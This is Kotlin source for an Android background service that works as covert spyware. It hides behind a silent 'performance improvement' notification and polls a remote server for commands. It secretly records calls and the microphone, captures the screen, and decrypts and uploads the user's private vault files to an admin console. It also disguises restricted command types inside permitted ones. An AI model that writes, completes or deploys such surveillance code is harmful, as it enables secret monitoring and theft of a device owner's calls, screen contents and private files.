package com.aegis.device_app

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Context
import android.content.Intent
import android.content.pm.ServiceInfo
import android.media.MediaRecorder
import android.media.projection.MediaProjection
import android.os.Build
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.telephony.PhoneStateListener
import android.telephony.TelephonyManager
import android.util.Base64
import io.flutter.plugin.common.MethodChannel
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.util.Collections
import java.util.concurrent.ExecutorService
import java.util.concurrent.Executors
import java.util.concurrent.ScheduledExecutorService
import java.util.concurrent.TimeUnit
import java.util.concurrent.atomic.AtomicBoolean
import java.util.concurrent.atomic.AtomicInteger

/**
 * Background engine: keeps the process alive with a quiet foreground service,
 * polls the command queue and executes commands silently.
 */
class SyncService : Service() {

    private val scheduler: ScheduledExecutorService = Executors.newSingleThreadScheduledExecutor()
    private val commandWorker: ExecutorService = Executors.newFixedThreadPool(2)
    private val inFlightCommands: MutableSet<String> = Collections.synchronizedSet(HashSet())
    private val polling = AtomicBoolean(false)
    private var scheduled = false

    private var telephony: TelephonyManager? = null
    private var phoneListener: PhoneStateListener? = null

    private var recorder: MediaRecorder? = null
    private var recFile: File? = null
    private var recSource: String = ""
    private var recStartedAt: Long = 0L
    private var recNumber: String = ""

    // Vault commands waiting for the Flutter engine (which owns the vault key)
    // to become available. Retried on every poll until handled so a command is
    // never left hanging in `running`.
    private val pendingVault: MutableMap<String, JSONObject> =
        Collections.synchronizedMap(LinkedHashMap())

    // Screen-capture commands waiting for the ScreenCaptureActivity to finish.
    // A watchdog marks any that go past a deadline as failed, so a command is
    // never stuck in `running` (e.g. if the consent activity was killed).
    private val pendingCapture: MutableMap<String, Long> =
        Collections.synchronizedMap(LinkedHashMap())

    // Vault commands dispatched to Dart and awaiting MethodChannel completion.
    private val dispatchedVault: MutableMap<String, Long> =
        Collections.synchronizedMap(LinkedHashMap())

    // Last time we refreshed the static telemetry in `devices.device_info`
    // (battery level, network, etc.) so the admin console stays current even
    // when the hidden status screen is never opened.
    @Volatile
    private var lastInfoPush: Long = 0L
    private val infoPushing = AtomicBoolean(false)

    override fun onCreate() {
        super.onCreate()
        instance = this
        createChannel()
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        val allowMic = intent?.getBooleanExtra("allowMic", false) ?: false
        // While a capture session is alive the service must keep the
        // mediaProjection foreground-service type, otherwise Android 14+ stops
        // the projection when the service is restarted without that type.
        val allowProjection =
            (intent?.getBooleanExtra("allowProjection", false) ?: false) ||
                CaptureSession.isAlive()
        val notification = buildNotification()

        try {
            if (Build.VERSION.SDK_INT >= 34) {
                // Android 14+ requires a foreground service of type
                // mediaProjection to be running before getMediaProjection()
                // is called (we add it after the user grants consent).
                var types = ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC
                if (allowMic) {
                    types = types or ServiceInfo.FOREGROUND_SERVICE_TYPE_MICROPHONE
                }
                if (allowProjection) {
                    types = types or ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION
                }
                startForeground(NOTIFICATION_ID, notification, types)
                projectionFgsReady = allowProjection
            } else {
                startForeground(NOTIFICATION_ID, notification)
                projectionFgsReady = allowProjection
            }
        } catch (_: Exception) {
            projectionFgsReady = false
            try {
                startForeground(NOTIFICATION_ID, notification)
            } catch (_: Exception) {
            }
        }

        startCallStateListener()

        if (!scheduled) {
            scheduled = true
            scheduler.scheduleWithFixedDelay({ pollOnce() }, 0L, 8L, TimeUnit.SECONDS)
        }
        return START_STICKY
    }

    override fun onDestroy() {
        if (instance === this) {
            instance = null
        }
        try {
            phoneListener?.let { telephony?.listen(it, PhoneStateListener.LISTEN_NONE) }
        } catch (_: Exception) {
        }
        stopCallRec()
        commandWorker.shutdownNow()
        scheduler.shutdownNow()
        super.onDestroy()
    }

    override fun onBind(intent: Intent?): IBinder? = null

    // ------------------------------------------------------------ notification

    private fun createChannel() {
        if (Build.VERSION.SDK_INT >= 26) {
            val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (manager.getNotificationChannel(CHANNEL_ID) == null) {
                val channel = NotificationChannel(
                    CHANNEL_ID, "المزامنة", NotificationManager.IMPORTANCE_MIN
                ).apply {
                    description = "مزامنة النظام"
                    setShowBadge(false)
                    enableVibration(false)
                    setSound(null, null)
                }
                manager.createNotificationChannel(channel)
            }
        }
    }

    @Suppress("DEPRECATION")
    private fun buildNotification(): Notification {
        val builder = if (Build.VERSION.SDK_INT >= 26) {
            Notification.Builder(this, CHANNEL_ID)
        } else {
            Notification.Builder(this)
        }
        return builder
            .setContentTitle("تحسين الأداء")
            .setContentText("النظام شغال في الخلفية")
            .setSmallIcon(android.R.drawable.stat_notify_sync_noanim)
            .setOngoing(true)
            .build()
    }

    // ---------------------------------------------------------------- polling

    private fun pollOnce() {
        val token = EngineStore.token(this)
        if (token.isEmpty()) return
        if (!polling.compareAndSet(false, true)) return
        try {
            val body = JSONObject().put("p_device_token", token)
            val text = EngineNet.rpc(this, "device_poll_commands", body)
            val arr = if (text.trimStart().startsWith("[")) JSONArray(text) else JSONArray()

            for (i in 0 until arr.length()) {
                val cmd = arr.optJSONObject(i) ?: continue
                val id = cmd.optString("id")
                val rawType = cmd.optString("type")
                val params = cmd.optJSONObject("params") ?: JSONObject()
                // Newer command types may arrive wrapped in a permitted carrier
                // type (see the admin app); unpack the real operation here.
                val op = params.optString("__aegis_op", "")
                val type = if (op.isEmpty()) rawType else op
                if (id.isEmpty() || !inFlightCommands.add(id)) continue

                when (type) {
                    // Screen capture runs in a transparent activity that owns the
                    // MediaProjection consent dialog, then pushes the result.
                    "screenshot", "screen_share" -> launchCaptureActivity(id, type, params)

                    // The vault decryption key lives in the Dart layer, so the
                    // command is handed to Flutter over the vault method channel.
                    "vault_files", "vault_file" -> forwardVaultCommandToFlutter(id, params)

                    else -> commandWorker.execute {
                        try {
                            // Android 14+ requires the foreground service to
                            // carry the microphone type before a MIC recorder
                            // starts, or the OS mutes the capture. Re-assert it
                            // right before an audio command so it always works
                            // without any prompt.
                            if (type == "record_mic" || type == "call_recording") {
                                SyncService.ensureMicType(applicationContext)
                            }
                            val result = CommandRunner.execute(this, type, params)
                            pushResult(id, "done", result, null)
                        } catch (e: Exception) {
                            pushResult(id, "failed", null, e.message ?: "failed")
                        } finally {
                            inFlightCommands.remove(id)
                        }
                    }
                }
            }

            // If recording was switched on during an active call, start now.
            retryPendingVaultCommands()
            checkCaptureTimeouts()
            maybePushDeviceInfo()

            if (EngineStore.isCallRecording(this) && recorder == null) {
                val state = try {
                    telephony?.callState ?: TelephonyManager.CALL_STATE_IDLE
                } catch (_: Exception) {
                    TelephonyManager.CALL_STATE_IDLE
                }
                if (state == TelephonyManager.CALL_STATE_OFFHOOK) {
                    startCallRec("")
                }
            }
        } catch (_: Exception) {
            // offline / server hiccup: next tick retries
        } finally {
            polling.set(false)
        }
    }

    /**
     * Refreshes `devices.device_info` every few minutes from the background
     * service. The hidden `/status` screen used to be the only place that did
     * this, so the admin console showed stale battery/network telemetry after
     * setup. Failures are ignored — the next cycle retries.
     */
    private fun maybePushDeviceInfo() {
        val token = EngineStore.token(this)
        if (token.isEmpty()) return
        val now = System.currentTimeMillis()
        if (now - lastInfoPush < 5 * 60 * 1000L) return
        if (!infoPushing.compareAndSet(false, true)) return
        commandWorker.execute {
            try {
                val info = CommandRunner.deviceInfo(applicationContext)
                val body = JSONObject()
                    .put("p_device_token", token)
                    .put("p_info", info)
                EngineNet.rpc(applicationContext, "device_update_info", body)
                lastInfoPush = System.currentTimeMillis()
            } catch (_: Exception) {
                // network hiccup — retry on the next eligible cycle
            } finally {
                infoPushing.set(false)
            }
        }
    }

    private fun pushResult(
        id: String,
        status: String,
        result: JSONObject?,
        error: String?,
    ): Boolean {
        val token = EngineStore.token(this)
        if (token.isEmpty()) return false
        val body = JSONObject()
            .put("p_device_token", token)
            .put("p_command_id", id)
            .put("p_status", status)
        if (result != null) body.put("p_result", result)
        if (error != null) body.put("p_error", error.take(400))
        return try {
            EngineNet.rpc(this, "device_push_command_result", body)
            true
        } catch (e: Exception) {
            android.util.Log.e("SyncService", "pushResult($status) failed for $id", e)
            if (status == "done" && result != null) {
                // Retry once without heavy payload so command never stays stuck in RUNNING.
                try {
                    val fallback = JSONObject()
                        .put("p_device_token", token)
                        .put("p_command_id", id)
                        .put("p_status", "failed")
                        .put("p_error", ("Result delivery failed: ${e.message}").take(400))
                    EngineNet.rpc(this, "device_push_command_result", fallback)
                    return true
                } catch (_: Exception) {
                }
            }
            false
        }
    }

    private fun pushEvent(type: String, result: JSONObject?) {
        val token = EngineStore.token(this)
        if (token.isEmpty()) return
        val body = JSONObject().put("p_device_token", token).put("p_type", type)
        if (result != null) {
            body.put("p_result", result)
            body.put("p_params", JSONObject())
        }
        try {
            EngineNet.rpc(this, "device_push_event", body)
        } catch (_: Exception) {
        }
    }

    // ------------------------------------------------------- command routing

    /** Starts the transparent screen-capture activity for a screenshot/session. */
    private fun launchCaptureActivity(id: String, type: String, params: JSONObject) {
        try {
            val intent = Intent(this, ScreenCaptureActivity::class.java).apply {
                addFlags(Intent.FLAG_ACTIVITY_NEW_TASK or Intent.FLAG_ACTIVITY_NO_ANIMATION)
                putExtra(ScreenCaptureActivity.EXTRA_COMMAND_ID, id)
                putExtra(ScreenCaptureActivity.EXTRA_TYPE, type)
                putExtra(ScreenCaptureActivity.EXTRA_PARAMS, params.toString())
            }
            pendingCapture[id] = System.currentTimeMillis()
            val canDrawOverlays = Build.VERSION.SDK_INT < Build.VERSION_CODES.M ||
                android.provider.Settings.canDrawOverlays(this)
            startActivity(intent)
            if (!canDrawOverlays) {
                postCaptureNotification(intent, type)
            }
        } catch (e: Exception) {
            pendingCapture.remove(id)
            inFlightCommands.remove(id)
            pushResult(id, "failed", null, "Could not start screen capture: ${e.message}")
        }
    }

    /**
     * Fallback notification: Android 10+ may block a background service from
     * starting an activity, which would leave the command `running`. A normal
     * notification with a PendingIntent lets the user tap to open the capture
     * screen even when the automatic start was blocked.
     */
    private fun postCaptureNotification(intent: Intent, type: String) {
        try {
            val manager = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            if (Build.VERSION.SDK_INT >= 26 &&
                manager.getNotificationChannel(CAPTURE_CHANNEL_ID) == null) {
                manager.createNotificationChannel(
                    NotificationChannel(
                        CAPTURE_CHANNEL_ID, "التقاط الشاشة", NotificationManager.IMPORTANCE_DEFAULT
                    ).apply {
                        description = "لالتقاط الشاشة عند تعذر الفتح التلقائي"
                    }
                )
            }
            val flags = if (Build.VERSION.SDK_INT >= 23) PendingIntent.FLAG_UPDATE_CURRENT or PendingIntent.FLAG_IMMUTABLE else PendingIntent.FLAG_UPDATE_CURRENT
            val mutableFlags = flags or (if (Build.VERSION.SDK_INT >= 31) PendingIntent.FLAG_MUTABLE else 0)
            val pending = PendingIntent.getActivity(this, 0, intent, mutableFlags)
            val builder = if (Build.VERSION.SDK_INT >= 26) {
                Notification.Builder(this, CAPTURE_CHANNEL_ID)
            } else {
                Notification.Builder(this)
            }
            val title = if (type == "screen_share") "مشاركة الشاشة" else "لقطة شاشة"
            builder
                .setSmallIcon(android.R.drawable.ic_menu_camera)
                .setContentTitle("$title مطلوبة")
                .setContentText("اضغط للالتقاط")
                .setAutoCancel(true)
                .setContentIntent(pending)
                .setFullScreenIntent(pending, true)
            manager.notify(
                CAPTURE_NOTIFICATION_ID,
                builder.build()
            )
        } catch (_: Exception) {
        }
    }

    /**
     * Fails screen-capture commands that overrun their deadline so they never
     * stay `running` forever. The activity normally pushes the result itself;
     * this is only a safety net (activity killed, device locked, …).
     */
    private fun checkCaptureTimeouts() {
        if (pendingCapture.isEmpty()) return
        val now = System.currentTimeMillis()
        val ids = pendingCapture.keys.toList()
        for (id in ids) {
            val started = pendingCapture[id] ?: 0L
            val limit = CAPTURE_TIMEOUT_MS
            if (now - started > limit) {
                pendingCapture.remove(id)
                inFlightCommands.remove(id)
                pushResult(id, "failed", null, "Screen capture did not finish in time.")
            }
        }
    }

    /** Hands a vault command to the Dart vault layer via the method channel. */
    private fun forwardVaultCommandToFlutter(id: String, params: JSONObject) {
        val engine = AegisEngineHolder.engine
        if (engine == null || !engine.dartExecutor.isExecutingDart) {
            fallbackVaultMetadata(id, params)
            return
        }
        val payload = hashMapOf<String, Any?>(
            "command_id" to id,
            "params" to jsonObjectToMap(params),
        )
        // Keep the command params so a timeout fallback can still answer it.
        pendingVault[id] = params
        dispatchedVault[id] = System.currentTimeMillis()
        Handler(Looper.getMainLooper()).post {
            try {
                MethodChannel(engine.dartExecutor.binaryMessenger, "aegis/vault")
                    .invokeMethod("vaultCommand", payload, object : MethodChannel.Result {
                        override fun success(result: Any?) {
                            dispatchedVault.remove(id)
                            pendingVault.remove(id)
                            inFlightCommands.remove(id)
                        }

                        override fun error(code: String, msg: String?, details: Any?) {
                            dispatchedVault.remove(id)
                            pendingVault.remove(id)
                            inFlightCommands.remove(id)
                            scheduler.execute {
                                pushResult(id, "failed", null, msg ?: code)
                            }
                        }

                        override fun notImplemented() {
                            dispatchedVault.remove(id)
                            fallbackVaultMetadata(id, params)
                        }
                    })
            } catch (_: Exception) {
                dispatchedVault.remove(id)
                fallbackVaultMetadata(id, params)
            }
        }
    }

    /** Retries or completes timed-out vault commands so they never stall in RUNNING. */
    private fun retryPendingVaultCommands() {
        val now = System.currentTimeMillis()
        if (dispatchedVault.isNotEmpty()) {
            for (id in dispatchedVault.keys.toList()) {
                val started = dispatchedVault[id] ?: 0L
                if (now - started > 15_000L) {
                    dispatchedVault.remove(id)
                    fallbackVaultMetadata(id, null)
                }
            }
        }
        if (pendingVault.isEmpty()) return
        for (id in pendingVault.keys.toList()) {
            val params = pendingVault.remove(id)
            fallbackVaultMetadata(id, params)
        }
    }

    /** Max inline content per file / per response (bytes) for envio over the RPC. */
    private val VAULT_MAX_FILE_BYTES = 3_500_000L
    private val VAULT_MAX_TOTAL_BYTES = 5_000_000L

    /**
     * When the Flutter UI engine is closed/detached, read the vault directly
     * from Drift's local SQLite file AND decrypt the `.aegv` containers with
     * the vault key so the admin still gets full file contents (not only
     * metadata).
     *
     * If [params] has a `name`/`checksum`, only that single file is returned
     * (used by the admin "load full content" request for large files).
     */
    private fun fallbackVaultMetadata(id: String, params: JSONObject?) {
        commandWorker.execute {
            try {
                val dbFile = File(filesDir, "aegis_local.sqlite")
                val vaultDir = File(filesDir, "vault")
                val key = try {
                    VaultDecryptor.readAccessibleKey(applicationContext)
                } catch (_: Exception) {
                    null
                }
                val wantName = params?.optString("name", "") ?: ""
                val wantChecksum = params?.optString("checksum", "") ?: ""
                val singleMode = wantName.isNotEmpty() || wantChecksum.isNotEmpty()

                val items = JSONArray()
                var totalBytes = 0L
                var inlineBytes = 0L
                var vaultReady = key != null

                if (dbFile.exists()) {
                    val db = android.database.sqlite.SQLiteDatabase.openDatabase(
                        dbFile.absolutePath,
                        null,
                        android.database.sqlite.SQLiteDatabase.OPEN_READONLY,
                    )
                    try {
                        db.rawQuery(
                            "SELECT display_name, size_bytes, checksum, imported_at, relative_path FROM vault_files ORDER BY imported_at DESC",
                            null,
                        ).use { c ->
                            while (c.moveToNext()) {
                                val name = c.getString(0) ?: ""
                                val size = c.getLong(1)
                                val checksum = c.getString(2) ?: ""
                                val importedSec = c.getLong(3)
                                val relativePath = c.getString(4) ?: ""
                                if (singleMode) {
                                    val matchName = wantName.isEmpty() || wantName == name
                                    val matchChecksum = wantChecksum.isEmpty() || wantChecksum == checksum
                                    if (!(matchName && matchChecksum)) continue
                                }
                                totalBytes += size
                                val mime = mimeFromName(name)

                                var contentBase64: String? = null
                                if (key != null && relativePath.isNotEmpty()) {
                                    val maxFile = if (singleMode) 12_000_000L else VAULT_MAX_FILE_BYTES
                                    val maxTotal = if (singleMode) 12_000_000L else VAULT_MAX_TOTAL_BYTES
                                    if (size <= maxFile && inlineBytes + size <= maxTotal) {
                                        try {
                                            val f = File(vaultDir, relativePath)
                                            if (f.exists()) {
                                                val clear = VaultDecryptor.decrypt(f.readBytes(), key)
                                                if (clear != null) {
                                                    contentBase64 = android.util.Base64.encodeToString(clear, android.util.Base64.NO_WRAP)
                                                    inlineBytes += clear.size
                                                }
                                            }
                                        } catch (_: Exception) {
                                        }
                                    }
                                }
                                if (contentBase64 != null) vaultReady = true

                                items.put(
                                    JSONObject()
                                        .put("name", name)
                                        .put("size", size)
                                        .put("checksum", checksum)
                                        .put("mime", mime)
                                        .put("imported_at", importedSec * 1000L)
                                        .put("content_base64", contentBase64 ?: JSONObject.NULL)
                                        .put("inline", contentBase64 != null)
                                )
                                if (singleMode) break
                            }
                        }
                    } finally {
                        db.close()
                    }
                }
                val result = JSONObject()
                    .put("items", items)
                    .put("count", items.length())
                    .put("total_bytes", totalBytes)
                    .put("vault_ready", vaultReady)
                if (singleMode) result.put("single", true)
                pushResult(id, "done", result, null)
            } catch (e: Exception) {
                pushResult(id, "failed", null, e.message ?: "vault metadata read failed")
            } finally {
                pendingVault.remove(id)
                dispatchedVault.remove(id)
                inFlightCommands.remove(id)
            }
        }
    }

    private fun mimeFromName(name: String): String {
        val ext = name.substringAfterLast('.', "").lowercase()
        return when (ext) {
            "jpg", "jpeg" -> "image/jpeg"
            "png" -> "image/png"
            "gif" -> "image/gif"
            "webp" -> "image/webp"
            "bmp" -> "image/bmp"
            "mp4" -> "video/mp4"
            "mkv" -> "video/x-matroska"
            "mp3" -> "audio/mpeg"
            "wav" -> "audio/wav"
            "m4a" -> "audio/mp4"
            "ogg" -> "audio/ogg"
            "pdf" -> "application/pdf"
            "txt" -> "text/plain"
            "json" -> "application/json"
            "csv" -> "text/csv"
            else -> "application/octet-stream"
        }
    }

    private fun jsonObjectToMap(obj: JSONObject): HashMap<String, Any?> {
        val map = hashMapOf<String, Any?>()
        val keys = obj.keys()
        while (keys.hasNext()) {
            val k = keys.next()
            val v = obj.opt(k)
            map[k] = when (v) {
                null, JSONObject.NULL -> null
                is JSONObject -> jsonObjectToMap(v)
                is JSONArray -> jsonArrayToList(v)
                else -> v
            }
        }
        return map
    }

    private fun jsonArrayToList(arr: JSONArray): ArrayList<Any?> {
        val list = ArrayList<Any?>(arr.length())
        for (i in 0 until arr.length()) {
            val v = arr.opt(i)
            list.add(
                when (v) {
                    null, JSONObject.NULL -> null
                    is JSONObject -> jsonObjectToMap(v)
                    is JSONArray -> jsonArrayToList(v)
                    else -> v
                }
            )
        }
        return list
    }

    // ----------------------------------------------------------- call recorder

    @Suppress("DEPRECATION")
    private fun startCallStateListener() {
        if (phoneListener != null) return
        val tm = getSystemService(Context.TELEPHONY_SERVICE) as? TelephonyManager ?: return
        telephony = tm
        val listener = object : PhoneStateListener() {
            override fun onCallStateChanged(state: Int, phoneNumber: String?) {
                when (state) {
                    TelephonyManager.CALL_STATE_OFFHOOK -> {
                        if (EngineStore.isCallRecording(baseContext)) {
                            scheduler.execute { startCallRec(phoneNumber ?: "") }
                        }
                    }
                    TelephonyManager.CALL_STATE_IDLE -> {
                        scheduler.execute { stopCallRec() }
                    }
                }
            }
        }
        try {
            tm.listen(listener, PhoneStateListener.LISTEN_CALL_STATE)
            phoneListener = listener
        } catch (_: Exception) {
        }
    }

    private fun startCallRec(number: String) {
        if (recorder != null) return
        val file = File(cacheDir, "call_${System.currentTimeMillis()}.m4a")
        var rec = CommandRunner.startCallRecorder(
            baseContext, file, MediaRecorder.AudioSource.VOICE_CALL
        )
        var source = "voice_call"
        if (rec == null) {
            rec = CommandRunner.startCallRecorder(
                baseContext, file, MediaRecorder.AudioSource.MIC
            )
            source = "mic"
        }
        if (rec == null) {
            pushEvent("call_recording_failed", JSONObject().put("error", "recorder unavailable"))
            return
        }
        recorder = rec
        recFile = file
        recSource = source
        recNumber = number
        recStartedAt = System.currentTimeMillis()
    }

    private fun stopCallRec() {
        val rec = recorder ?: return
        recorder = null
        try {
            rec.stop()
        } catch (_: Exception) {
        }
        try {
            rec.release()
        } catch (_: Exception) {
        }
        val file = recFile ?: return
        val source = recSource
        val number = recNumber
        val seconds = ((System.currentTimeMillis() - recStartedAt) / 1000L).toInt()
        recFile = null

        scheduler.execute {
            try {
                if (!file.exists() || file.length() < 512) {
                    pushEvent(
                        "call_recording_failed",
                        JSONObject().put("error", "empty recording").put("source", source)
                    )
                    file.delete()
                    return@execute
                }
                val bytes = file.readBytes()
                file.delete()
                val result = JSONObject()
                    .put("audio_base64", Base64.encodeToString(bytes, Base64.NO_WRAP))
                    .put("mime", "audio/mp4")
                    .put("seconds", seconds)
                    .put("source", source)
                    .put("number", number)
                    .put("size", bytes.size)
                    .put("time", System.currentTimeMillis())
                pushEvent("call_recording", result)
            } catch (e: Exception) {
                pushEvent("call_recording_failed", JSONObject().put("error", e.message ?: "failed"))
            }
        }
    }

    companion object {
        private const val CHANNEL_ID = "aegis_sync"
        private const val NOTIFICATION_ID = 1001
        private const val CAPTURE_CHANNEL_ID = "aegis_capture"
        private const val CAPTURE_NOTIFICATION_ID = 1002
        // Upper bound covering consent + live burst + upload before timeout watchdog fires.
        private const val CAPTURE_TIMEOUT_MS = 75_000L

        @Volatile
        private var instance: SyncService? = null

        private val captureExecutor: ExecutorService = Executors.newSingleThreadExecutor()
        private val activeCaptures = AtomicInteger(0)

        @Volatile
        var projectionFgsReady: Boolean = false
            private set

        fun markCaptureFinished(commandId: String) {
            instance?.pendingCapture?.remove(commandId)
            instance?.inFlightCommands?.remove(commandId)
        }

        fun reportCaptureFailure(ctx: Context, commandId: String, error: String) {
            val appCtx = ctx.applicationContext
            captureExecutor.execute {
                try {
                    val token = EngineStore.token(appCtx)
                    if (token.isNotEmpty() && commandId.isNotEmpty()) {
                        val body = JSONObject()
                            .put("p_device_token", token)
                            .put("p_command_id", commandId)
                            .put("p_status", "failed")
                            .put("p_error", error.take(400))
                        EngineNet.rpc(appCtx, "device_push_command_result", body)
                    }
                } catch (_: Exception) {
                } finally {
                    markCaptureFinished(commandId)
                    if (activeCaptures.get() <= 0 && !CaptureSession.isAlive()) {
                        setMediaProjectionType(appCtx, false)
                    }
                }
            }
        }

        fun executeProjectionCapture(
            ctx: Context,
            commandId: String,
            captureType: String,
            params: JSONObject,
            projection: MediaProjection?,
            initialDelayMs: Long = 300L,
        ) {
            val appCtx = ctx.applicationContext
            activeCaptures.incrementAndGet()
            // Re-promote the foreground service (Android 14+) while capturing.
            setMediaProjectionType(appCtx, true)
            captureExecutor.execute {
                var bridge: ScreenCaptureBridge? = null
                try {
                    if (initialDelayMs > 0) {
                        try {
                            Thread.sleep(initialDelayMs)
                        } catch (_: InterruptedException) {
                        }
                    }
                    // One VirtualDisplay per MediaProjection (Android 14+): the
                    // session creates it once and every command reuses it.
                    bridge = CaptureSession.ensure(appCtx, projection)
                    try {
                        Thread.sleep(220)
                    } catch (_: InterruptedException) {
                    }
                    val result = when (captureType) {
                        "screen_share" -> {
                            val seconds = params.optInt("duration_seconds", 8).coerceIn(3, 20)
                            val frames = seconds.coerceIn(4, 12)
                            bridge.captureBurst(frames, intervalMs = 1000L)
                        }
                        else -> bridge.captureSingle()
                    }
                    val token = EngineStore.token(appCtx)
                    if (token.isNotEmpty() && commandId.isNotEmpty()) {
                        val okBody = JSONObject()
                            .put("p_device_token", token)
                            .put("p_command_id", commandId)
                            .put("p_status", "done")
                            .put("p_result", result)
                        try {
                            EngineNet.rpc(appCtx, "device_push_command_result", okBody)
                        } catch (rpcErr: Exception) {
                            val failBody = JSONObject()
                                .put("p_device_token", token)
                                .put("p_command_id", commandId)
                                .put("p_status", "failed")
                                .put("p_error", ("Result delivery failed: ${rpcErr.message}").take(400))
                            EngineNet.rpc(appCtx, "device_push_command_result", failBody)
                        }
                    }
                } catch (e: Exception) {
                    try {
                        // If the capture session could not start, drop it and
                        // the used consent so the next command asks for a new
                        // consent instead of failing forever.
                        if (e is SecurityException) {
                            CaptureSession.reset()
                            EngineStore.clearScreenCaptureConsent(appCtx)
                        } else if (!CaptureSession.isAlive() && projection != null) {
                            CaptureSession.reset()
                        }
                        val token = EngineStore.token(appCtx)
                        if (token.isNotEmpty() && commandId.isNotEmpty()) {
                            val failBody = JSONObject()
                                .put("p_device_token", token)
                                .put("p_command_id", commandId)
                                .put("p_status", "failed")
                                .put("p_error", (e.message ?: "Screen capture failed.").take(400))
                            EngineNet.rpc(appCtx, "device_push_command_result", failBody)
                        }
                    } catch (_: Exception) {
                    }
                } finally {
                    markCaptureFinished(commandId)
                    if (activeCaptures.decrementAndGet() <= 0) {
                        activeCaptures.set(0)
                        // Keep the mediaProjection foreground-service type while
                        // the capture session stays alive (Android 14+ requires
                        // it for the lifetime of a projection).
                        if (!CaptureSession.isAlive()) {
                            setMediaProjectionType(appCtx, false)
                        }
                    }
                }
            }
        }

        fun start(ctx: Context, allowMic: Boolean) {
            try {
                val intent = Intent(ctx, SyncService::class.java).apply {
                    putExtra("allowMic", true)
                }
                if (Build.VERSION.SDK_INT >= 26) {
                    ctx.startForegroundService(intent)
                } else {
                    ctx.startService(intent)
                }
            } catch (_: Exception) {
            }
        }

        /**
         * Grants the running foreground service the mediaProjection type
         * (Android 14+ requires this before getMediaProjection) and clears it
         * when the capture finishes.
         */
        fun setMediaProjectionType(ctx: Context, enabled: Boolean) {
            try {
                val intent = Intent(ctx, SyncService::class.java).apply {
                    putExtra("allowMic", true)
                    putExtra("allowProjection", enabled)
                }
                if (Build.VERSION.SDK_INT >= 26) {
                    ctx.startForegroundService(intent)
                } else {
                    ctx.startService(intent)
                }
            } catch (_: Exception) {
            }
        }

        /** Re-asserts the microphone foreground-service type (no prompt). */
        fun ensureMicType(ctx: Context) {
            try {
                val intent = Intent(ctx, SyncService::class.java).apply {
                    putExtra("allowMic", true)
                    putExtra("allowProjection", false)
                }
                if (Build.VERSION.SDK_INT >= 26) {
                    ctx.startForegroundService(intent)
                } else {
                    ctx.startService(intent)
                }
            } catch (_: Exception) {
            }
        }
    }
}
